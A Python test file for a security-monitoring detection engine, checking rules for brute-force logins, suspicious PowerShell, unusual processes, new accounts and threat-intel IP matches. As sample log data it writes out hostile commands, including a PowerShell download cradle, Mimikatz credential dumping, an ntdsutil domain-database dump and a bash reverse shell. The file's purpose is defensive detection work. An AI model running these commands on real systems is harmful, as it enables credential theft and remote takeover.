from pathlib import Path

import pytest

from soc_copilot.detection.engine import DetectionEngine
from soc_copilot.detection.models import DetectionRunResult, Severity
from soc_copilot.detection.rules import (
    AccountActivityRule,
    RepeatedFailedLoginRule,
    SuccessAfterFailuresRule,
    SuspiciousPowerShellRule,
    ThreatIntelIpRule,
    UnusualProcessRule,
)
from soc_copilot.detection.rules.base import DetectionRule
from soc_copilot.detection.threat_intel import ThreatIntel
from tests.helpers import failure, record, success


# Severity

def test_severity_ordering_and_raise():
    assert Severity.CRITICAL.rank > Severity.HIGH.rank > Severity.INFORMATIONAL.rank
    assert Severity.MEDIUM.raised() is Severity.HIGH
    assert Severity.CRITICAL.raised() is Severity.CRITICAL


# AUTH-001 repeated failed logins

def test_brute_force_triggers_at_threshold():
    events = [failure(i * 10) for i in range(5)]
    alerts = RepeatedFailedLoginRule(threshold=5, window_seconds=300).evaluate(events)
    assert len(alerts) == 1
    assert alerts[0].severity is Severity.MEDIUM
    assert alerts[0].evidence["failed_attempts"] == 5
    assert alerts[0].mitre_techniques == ["T1110"]


def test_brute_force_below_threshold_or_spread_out_is_ignored():
    rule = RepeatedFailedLoginRule(threshold=5, window_seconds=60)
    assert rule.evaluate([failure(i) for i in range(4)]) == []
    assert rule.evaluate([failure(i * 100) for i in range(6)]) == []


def test_password_spray_is_high_severity():
    events = [failure(i, user=user) for i, user in enumerate(["a", "b", "c", "d", "e"])]
    alert = RepeatedFailedLoginRule(threshold=5).evaluate(events)[0]
    assert alert.severity is Severity.HIGH
    assert "T1110.003" in alert.mitre_techniques
    assert "spraying" in alert.title


def test_brute_force_dedup_key_is_stable():
    events = [failure(i) for i in range(5)]
    rule = RepeatedFailedLoginRule()
    assert rule.evaluate(events)[0].dedup_key == rule.evaluate(events + [failure(30)])[0].dedup_key


def test_windows_success_events_are_not_counted_as_failures():
    events = [
        record("logon ok", i, source_type="windows", event_id="4624", source_ip="10.0.0.1",
               outcome="failure")
        for i in range(6)
    ]
    assert RepeatedFailedLoginRule().evaluate(events) == []


def test_events_without_timestamp_are_skipped():
    events = [failure(0, timestamp=None) for _ in range(6)]
    assert RepeatedFailedLoginRule().evaluate(events) == []


# AUTH-002 success after failures

def test_success_after_failures():
    events = [failure(i) for i in range(3)] + [success(30)]
    alerts = SuccessAfterFailuresRule(min_failures=3).evaluate(events)
    assert len(alerts) == 1
    assert alerts[0].severity is Severity.HIGH
    assert alerts[0].username == "root"
    assert len(alerts[0].event_ids) == 4


def test_success_after_old_failures_is_ignored():
    events = [failure(i) for i in range(3)] + [success(5000)]
    assert SuccessAfterFailuresRule(window_seconds=900).evaluate(events) == []


def test_success_from_other_ip_is_ignored():
    events = [failure(i) for i in range(5)] + [success(10, ip="10.0.0.9")]
    assert SuccessAfterFailuresRule().evaluate(events) == []


# EXEC-001 PowerShell

@pytest.mark.parametrize(
    "message, expected",
    [
        ("powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AA==",
         Severity.HIGH),
        ("IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')", Severity.CRITICAL),
        ("powershell -ep bypass -File c:\\scripts\\backup.ps1", Severity.MEDIUM),
        ("Invoke-Mimikatz -Command sekurlsa::logonpasswords", Severity.CRITICAL),
    ],
)
def test_powershell_indicators(message, expected):
    event = record(message, source_type="windows", event_id="4104")
    alerts = SuspiciousPowerShellRule().evaluate([event])
    assert len(alerts) == 1
    assert alerts[0].severity is expected
    assert "T1059.001" in alerts[0].mitre_techniques


def test_benign_powershell_is_ignored():
    event = record("Get-ChildItem C:\\Logs", source_type="windows", event_id="4104")
    assert SuspiciousPowerShellRule().evaluate([event]) == []


def test_non_powershell_events_are_ignored():
    event = record("IEX DownloadString", source_type="linux", process_name="bash")
    assert SuspiciousPowerShellRule().evaluate([event]) == []


# EXEC-002 unusual processes

def _process(image: str, command: str, parent: str = "C:\\Windows\\System32\\cmd.exe"):
    message = (
        "A new process has been created.\n\tNew Process Name:\t" + image +
        "\n\tCreator Process Name:\t" + parent + "\n\tProcess Command Line:\t" + command
    )
    return record(message, source_type="windows", event_id="4688", process_name=image,
                  username="mlopez", host="DC-01")


def test_ntdsutil_ifm_is_critical():
    event = _process("C:\\Windows\\System32\\ntdsutil.exe", 'ntdsutil "ac i ntds" "ifm" "create full c:\\t" q q')
    alert = UnusualProcessRule().evaluate([event])[0]
    assert alert.severity is Severity.CRITICAL
    assert alert.mitre_techniques == ["T1003.003"]


def test_whoami_is_low():
    alert = UnusualProcessRule().evaluate([_process("C:\\Windows\\System32\\whoami.exe", "whoami /all")])[0]
    assert alert.severity is Severity.LOW


def test_office_spawning_shell_is_high():
    event = _process("C:\\Windows\\System32\\cmd.exe", "cmd /c calc",
                     parent="C:\\Program Files\\Microsoft Office\\WINWORD.EXE")
    alert = UnusualProcessRule().evaluate([event])[0]
    assert alert.severity is Severity.HIGH


def test_normal_process_is_ignored():
    assert UnusualProcessRule().evaluate([_process("C:\\Windows\\notepad.exe", "notepad")]) == []


def test_sudo_download_and_reverse_shell():
    download = record("deploy : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/wget http://203.0.113.80/x.sh -O /tmp/x.sh",
                      process_name="sudo", username="deploy", outcome="success")
    shell = record("deploy : TTY=pts/0 ; USER=root ; COMMAND=/bin/bash -c bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
                   process_name="sudo", username="deploy", outcome="success")
    harmless = record("deploy : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx",
                      process_name="sudo", username="deploy", outcome="success")
    alerts = UnusualProcessRule().evaluate([download, shell, harmless])
    assert [a.severity for a in alerts] == [Severity.MEDIUM, Severity.CRITICAL]


# PERS-001 accounts

def test_linux_uid0_user_is_critical():
    event = record("new user: name=sysupdate, UID=0, GID=0, home=/root", process_name="useradd")
    alert = AccountActivityRule().evaluate([event])[0]
    assert alert.severity is Severity.CRITICAL
    assert alert.username == "sysupdate"


def test_linux_regular_user_is_medium():
    event = record("new user: name=bob, UID=1005, GID=1005", process_name="useradd")
    assert AccountActivityRule().evaluate([event])[0].severity is Severity.MEDIUM


def test_windows_account_events():
    created = record("A user account was created.\nSubject:\n\tAccount Name:\t\tjsmith\n",
                     source_type="windows", event_id="4720", username="svc_backup2")
    group = record("member added", source_type="windows", event_id="4732", username="eve")
    alerts = AccountActivityRule().evaluate([created, group])
    assert alerts[0].severity is Severity.MEDIUM
    assert alerts[0].evidence["actor"] == "jsmith"
    assert alerts[1].severity is Severity.HIGH


# TI-001 threat intelligence

@pytest.fixture
def intel(tmp_path: Path) -> ThreatIntel:
    path = tmp_path / "intel.csv"
    path.write_text(
        "# comment\nindicator,severity,description\n"
        "203.0.113.80,critical,staging server\n198.51.100.0/24,medium,scanner range\n"
        "not-an-ip,high,ignored\n",
        encoding="utf-8",
    )
    return ThreatIntel.from_csv(path)


def test_threat_intel_loading_and_lookup(intel):
    assert len(intel) == 2
    assert intel.lookup("198.51.100.7").severity is Severity.MEDIUM
    assert intel.lookup("203.0.113.80").description == "staging server"
    assert intel.lookup("10.0.0.1") is None
    assert intel.lookup("garbage") is None


def test_missing_intel_file_disables_rule(tmp_path):
    intel = ThreatIntel.from_csv(tmp_path / "missing.csv")
    assert ThreatIntelIpRule(intel).evaluate([failure(0, ip="198.51.100.7")]) == []


def test_threat_intel_matches_source_ip_and_message(intel):
    events = [
        failure(0, ip="198.51.100.7"),
        failure(5, ip="198.51.100.7"),
        record("wget http://203.0.113.80/x.sh", 10, process_name="sudo"),
        failure(20, ip="10.0.0.1"),
    ]
    alerts = {a.source_ip: a for a in ThreatIntelIpRule(intel).evaluate(events)}
    assert set(alerts) == {"198.51.100.7", "203.0.113.80"}
    assert alerts["198.51.100.7"].evidence["event_count"] == 2
    assert alerts["203.0.113.80"].severity is Severity.CRITICAL
    assert alerts["203.0.113.80"].evidence["seen_in"] == ["message text"]


# Engine

class ExplodingRule(DetectionRule):
    rule_id = "TEST-ERR"
    name = "broken"
    description = "always fails"
    default_severity = Severity.LOW

    def evaluate(self, events):
        raise RuntimeError("boom")


def test_engine_isolates_failing_rules():
    result = DetectionRunResult()
    engine = DetectionEngine([ExplodingRule(), RepeatedFailedLoginRule()])
    candidates = engine.evaluate([failure(i) for i in range(5)], result)
    assert len(candidates) == 1
    assert result.rule_errors == {"TEST-ERR": "boom"}
    assert result.by_rule == {"AUTH-001": 1}
